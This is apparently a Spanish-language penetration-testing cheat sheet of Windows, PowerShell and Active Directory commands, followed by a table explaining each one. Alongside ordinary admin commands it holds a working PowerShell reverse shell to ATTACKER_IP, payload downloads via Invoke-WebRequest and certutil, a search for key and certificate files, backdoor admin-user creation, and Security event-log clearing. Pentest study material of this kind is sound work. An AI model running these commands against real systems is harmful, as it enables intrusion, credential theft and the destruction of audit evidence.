---
tags: [windows, powershell, cmd, active-directory, comandos]
---

# 09 - Windows y PowerShell

Comandos de administración, diagnóstico y enumeración autorizada de sistemas Windows / Active Directory.

## PowerShell base

```powershell
$PSVersionTable
Get-Command | Where-Object Name -like '*net*'
Get-Help <cmdlet> -Examples
Get-Alias | Where-Object Definition -like '*Get-ChildItem*'
Set-ExecutionPolicy -Scope Process Bypass     # solo para el proceso actual
(Get-Date).ToString('yyyy-MM-dd HH:mm:ss')
```

## Archivos y directorios

```powershell
Get-ChildItem -Force -Recurse C:\Users
Get-ChildItem -File | Sort-Object Length -Descending | Select-Object -First 10 Name,Length
Get-Content -Tail 50 C:\Windows\system32\drivers\etc\hosts
Select-String -Path *.log -Pattern 'ERROR|FAIL'
Copy-Item -Recurse origen destino
Move-Item origen destino
Remove-Item -Recurse -Force ruta
New-Item -ItemType Directory -Force ruta
Get-FileHash archivo -Algorithm SHA256
Get-ChildItem -Recurse -Include *.key,*.pem,*.pfx,*.config C:\ 2>$null
```

## Procesos y servicios

```powershell
Get-Process | Sort-Object CPU -Descending | Select-Object -First 15
Get-Process -Name <nombre> | Stop-Process -Force
Get-CimInstance Win32_Process | Select-Object ProcessId,Name,CommandLine
Get-Service | Where-Object Status -eq Running
Get-Service -Name sshd | Start-Service
Set-Service -Name spooler -StartupType Disabled
Get-CimInstance Win32_StartupCommand
Get-ScheduledTask | Where-Object State -ne Disabled
schtasks /query /fo LIST /v
```

## Red

```powershell
ipconfig /all
Get-NetIPAddress | Format-Table
Get-NetRoute
Get-NetTCPConnection -State Listen | Select-Object LocalAddress,LocalPort,OwningProcess
Test-NetConnection TARGET -Port 445
Resolve-DnsName DOMAIN -Type A
Get-NetAdapter | Where-Object Status -eq Up
netstat -ano | findstr :445
route print
arp -a
New-NetFirewallRule -DisplayName 'Lab' -Direction Inbound -LocalPort 4444 -Protocol TCP -Action Allow
Invoke-WebRequest -Uri http://ATTACKER_IP:8000/shell.exe -OutFile C:\Windows\Temp\shell.exe
Invoke-RestMethod -Uri http://TARGET/api | ConvertTo-Json -Depth 5
```

## Usuarios, grupos y permisos

```powershell
whoami /all
Get-LocalUser | Select-Object Name,Enabled,LastLogon
Get-LocalGroupMember -Group 'Administrators'
net user
net localgroup administrators
net user USER PASSWORD /add
net localgroup administrators USER /add
Get-Acl C:\ruta | Format-List
icacls C:\ruta /grant USER:(OI)(CI)F
```

## Registry y event logs

```powershell
Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | Select-Object ProductName,CurrentBuild
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections
Get-WinEvent -LogName Security -MaxEvents 50 | Where-Object Id -eq 4624
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625; StartTime=(Get-Date).AddHours(-24)}
wevtutil qe Security /q:"*[System[(EventID=4624)]]" /c:20 /f:text
```

## Enumeración de Active Directory (autorizada)

```powershell
Get-ADDomain
Get-ADForest
Get-ADUser -Filter * -Properties SamAccountName,MemberOf,LastLogonDate | Select-Object -First 50
Get-ADGroupMember -Identity 'Domain Admins'
Get-ADComputer -Filter * | Select-Object Name,DNSHostName
Get-DomainSID
Get-ADUser -Identity USER -Properties * | Select-Object Name,SamAccountName,ServicePrincipalName
nltest /dclist:DOMAIN
net group "Domain Admins" /domain
```

## CMD clásico útil

```cmd
systeminfo
tasklist /v
wmic qfe list brief
wmic service get name,displayname,pathname,startmode | findstr /i "auto"
wmic product get name,version
net share
net session
netstat -ano
sc query state= all
reg query HKLM\SOFTWARE\... /s
certutil -urlcache -split -f http://ATTACKER_IP:8000/file.exe file.exe
```

## Reverse shell / payloads (solo en lab autorizado)

```powershell
# PowerShell TCP reverse shell (ver también [[05-REVERSE-SHELLS/Listeners y Payloads]])
$client = New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",4444)
$stream = $client.GetStream(); [byte[]]$b = 0..65535|%{0}
while (($i = $stream.Read($b,0,$b.Length)) -ne 0) {
  $d = [Text.Encoding]::ASCII.GetString($b,0,$i)
  $r = (iex $d 2>&1 | Out-String)
  $s = [Text.Encoding]::ASCII.GetBytes($r); $stream.Write($s,0,$s.Length)
}
$client.Close()
```

## Diagnóstico y limpieza

```powershell
sfc /scannow
DISM /Online /Cleanup-Image /RestoreHealth
Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 10
Get-EventLog -LogName System -EntryType Error -Newest 20
Clear-EventLog -LogName Security        # NO en auditorías reales: destruye evidencia
```

## ¿Para qué sirve cada comando?

### PowerShell base, archivos y Processes

| Comando | Para qué sirve | Detalle |
|---|---|---|
| `$PSVersionTable` | Versión de PowerShell y edición (.NET, OS) | Saber si estás en Windows PowerShell 5.1 o PowerShell 7 |
| `Get-Command \| Where-Object Name -like '*net*'` | Busca cmdlets por nombre | Equivale a `man -k` |
| `Get-Help <cmdlet> -Examples` | Muestra ayuda con ejemplos prácticos | Mejor forma de aprender un cmdlet |
| `Get-Alias \| Where-Object Definition -like '*Get-ChildItem*'` | Muestra alias (`ls`, `dir`, `cat`) | `Get-Alias ls` para uno concreto |
| `Set-ExecutionPolicy -Scope Process Bypass` | Permite ejecutar scripts **solo en este proceso** | No modifica el registro ni requiere admin |
| `Get-ChildItem -Force -Recurse` | Lista archivos incluyendo ocultos (`-Force`) y subcarpetas | `-File`, `-Include`, `Sort-Object Length -Descending` para los más grandes |
| `Get-Content -Tail 50` | Últimas 50 líneas de un archivo | `-Wait` sigue en vivo como `tail -f` |
| `Select-String -Pattern 'ERROR\|FAIL'` | Busca texto en archivos (equivalente a `grep`) | `-Path *.log -Context 2,2` para contexto |
| `Get-FileHash -Algorithm SHA256` | Calcula hash de un archivo | Verificar integridad / evidencia |
| `Get-Process \| Sort-Object CPU -Descending` | Procesos por consumo de CPU | `Get-Process -Name X \| Stop-Process -Force` para matar |
| `Get-CimInstance Win32_Process` | Información WMI/CIM rica, incluye **CommandLine** | `Select-Object ProcessId,Name,CommandLine` para ver argumentos |
| `Get-CimInstance Win32_StartupCommand` | Programas que arrancan con el usuario | Buscar persistencia |
| `Get-ScheduledTask \| Where-Object State -ne Disabled` | Tareas programadas activas | Persistencia clásica y ejecución como SYSTEM |
| `schtasks /query /fo LIST /v` | Detalle completo de tareas (incluye «Run As User») | Complemento del cmdlet anterior |

### Red, usuarios, registry y event logs

| Comando | Para qué sirve | Detalle |
|---|---|---|
| `ipconfig /all` | IP, máscara, gateway, DNS, DHCP, MAC | Primer comando de red |
| `Get-NetIPAddress` / `Get-NetRoute` / `Get-NetAdapter` | Objeto-based para IPs, rutas y adaptadores | Más estructurado que `ipconfig` |
| `Get-NetTCPConnection -State Listen \| Select LocalPort,OwningProcess` | Puertos abiertos y **PID** del proceso | Equivale a `ss -tulpn` |
| `Test-NetConnection TARGET -Port 445` | Comprueba si un puerto responde (Test-NetConnection + ping) | `-InformationLevel Quiet` devuelve solo True/False |
| `Resolve-DnsName DOMAIN -Type A` | Consulta DNS | `-Type MX/TXT/PTR` para otros registros |
| `netstat -ano \| findstr :445` | Conexiones y PID en CMD clásico | `-ano` = todos, numérico, con PID |
| `New-NetFirewallRule ... -Action Allow` | Crea regla de firewall de entrada | `Direction Inbound`, `LocalPort`, `Protocol` |
| `Invoke-WebRequest -Uri ... -OutFile` | Descarga un archivo via HTTP (equivalente a `curl`/`wget`) | `Invoke-RestMethod` convierte JSON automáticamente |
| `whoami /all` | Usuario, SID, grupos y **privilegios** (SeDebugPrivilege, SeImpersonatePrivilege…) | Imprescindible para [[08-PRIVESC-WINDOWS/Token Privileges]] |
| `Get-LocalUser` / `Get-LocalGroupMember -Group Administrators` | Usuarios locales y miembros de Administradores | Enumeración local |
| `net user` / `net localgroup administrators` | Versión CMD clásica | `net user USER PASS /add` crea usuario (autorizado) |
| `Get-Acl C:\ruta` / `icacls C:\ruta /grant USER:(OI)(CI)F` | Lee / modifica permisos NTFS | `(OI)(CI)F` = control total con herencia a objetos y contenedores |
| `Get-ItemProperty 'HKLM:\SOFTWARE\...'` | Lee claves del registro | `reg query ... /s` recursivo en CMD |
| `reg query "HKLM\...\Terminal Server" /v fDenyTSConnections` | Comprueba si RDP está habilitado (`0` = activo) | Revisar también `UserAuthentication` (NLA) |
| `Get-WinEvent -LogName Security -MaxEvents 50 \| Where-Object Id -eq 4624` | Filtra eventos de seguridad por ID | `4624` login OK, `4625` fallido, `4672` privilegios, `4688` proceso, `4720` usuario creado, `7045` servicio instalado, `1102` log borrado |
| `wevtutil qe Security /q:"*[System[(EventID=4624)]]" /c:20 /f:text` | Consulta EVTX desde CMD | Alternativa sin cmdlet |

### Active Directory y CMD

| Comando | Para qué sirve | Detalle |
|---|---|---|
| `Get-ADDomain` / `Get-ADForest` | Nombre de dominio, DC, nivel funcional, bosque | Requiere módulo RSAT AD |
| `Get-ADUser -Filter * -Properties ...` | Enumera usuarios con atributos concretos (`MemberOf`, `ServicePrincipalName`) | Filtrar por `Enabled -eq $true` |
| `Get-ADGroupMember -Identity 'Domain Admins'` | Miembros de un grupo privilegiado | Identificar objetivos de alto valor |
| `Get-ADComputer -Filter *` | Equipos unidos al dominio | Mapear superficie |
| `nltest /dclist:DOMAIN` | Lista de controladores de dominio | Localizar DCs |
| `systeminfo` | OS, build, hotfixes, RAM, dominio | Versión exacta para buscar CVEs |
| `wmic qfe list brief` | Hotfixes instalados (legado) | Comprobar si falta MS17-010 etc. |
| `wmic service get name,displayname,pathname,startmode` | Ruta y modo de arranque de servicios | Detectar [[08-PRIVESC-WINDOWS/Unquoted Service Paths]] y binarios editables |
| `sc query state= all` | Estado de todos los servicios | `sc qc SERVICIO` para `BINARY_PATH_NAME` |
| `certutil -urlcache -split -f URL archivo` | Descarga archivos con `certutil` (LOLBin) | En laboratorio autorizado; útil si `Invoke-WebRequest` está bloqueado |
| `sfc /scannow` / `DISM /Online /Cleanup-Image /RestoreHealth` | Repara archivos del sistema / imagen de componentes | Mantenimiento del equipo |

Ver [[17-ACTIVE-DIRECTORY/01 - AD Attack Path|AD Attack Path]] y [[05-REVERSE-SHELLS/Listeners y Payloads|Listeners y Payloads]].
